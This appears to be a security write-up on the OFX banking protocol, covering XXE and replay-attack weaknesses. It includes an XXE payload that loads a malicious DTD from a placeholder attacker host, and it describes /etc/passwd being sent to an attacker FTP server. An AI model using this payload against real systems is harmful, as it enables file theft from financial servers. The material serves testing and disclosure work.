Naturally, a range of security issues can present themselves.

The majority of security responsibilities outlined by the OFX protocol standard fall on the shoulders of the FI. 

These include, but are not limited to:

1. User operations, like who is authorised to transfer money, and how much, and from what account. 
2. User operations like allowed limits on withdrawals or number of withdrawals.
3. Context-Sensitive requirements around unusual history.
4. Typical application security concerns around data validation, typical XML security risks need to be looked for in particular.
5. Proper certificates rooted in an acceptable CA at the channel level. 
6. Replay attacks 
7. The protocol contains a number of platform specific risks, including addressing the risk of replay attacks, and proper password transmission. This is guaranteed by setting 'OFXSEC' to 'TYPE 1' - detailed below. (v 2.2 Specification - P.97) :
 
### Header Required

You'll get preciesly nowhere without setting this as a bare minimum in your requests:

`<?xml version="1.0"?><?OFX OFXHEADER="200" VERSION="202" SECURITY="NONE" OLDFILEUID="NONE" NEWFILEUID="NONE"?> `
Note that:
-This changes with the OFX version
-Schema are listed in the response when enumerating the OFX endpoint, and in the documentation.
 
##  XXE

The following request was used to prompt the vulnerable server into loading the malicious DTD file: 
`<!DOCTYPE a [<!ENTITY % asd SYSTEM "http://your.command.box/ftp.dtd"> %asd; %rrr;]>`
![](https://i.imgur.com/7hsJzSP.png)

The server then downloaded and processed the malicious DTD file:
![](https://i.imgur.com/oKBo9ni.png)

The file content"
![](https://i.imgur.com/8BWPXuG.png)

After the XML parser processed the malicious file it sent the content of /etc/passwd to the attacker controlled FTP server:

![](https://i.imgur.com/UW385k6.png)


## Replay Attack and Bruteforce

The OFX protocol does support authorization mechanisms designed to prevent replay attacks, this would appear as an <OFXSEC> type 1 </OFSEC>  tag within a request. This is rarely implemented. 

This shows the makeup of a valid OFX request. Note the lack of a vlid session token, nonce or `<OFXSEC>` tag. Note that 'DTClient' Parameter, which  has an old, reused timestamp. The formatting is correct, but the time is not. 

![](https://i.imgur.com/7hsJzSP.png)
The tag has also been used in a static manner for the entire test.  Typically, these can be reused indefinitely. 

![](https://i.imgur.com/kKe1WrR.png)

DTCLIENT is the date/time stamp generated from the client for the current request.  However there is no validation other than the value is a valid format accepted by OFX.

If an `OFXSEC `tag were present, they would be represented  as a valid session token, or an OFX `<tag>`  listed  as either of the following:

 `'<OFXSEC>TYPE1' OR <OFXSEC>NONE'.`

_“The goal of the Type 1 protocol is to protect the user password all the way to the destination OFX server. In the absence of client certificates, this password is the primary vehicle for client authentication and is therefore worthy of special consideration.”_

Without these protections, OFX is particularly exposed, as the standard is designed to allow for ‘batch’ transmissions of data, meaning that authentication and application data is exchanged in one message.  If an attack captures the batch transmission, the attacker can fraudulently or maliciously misuse the single captured request over and over. 

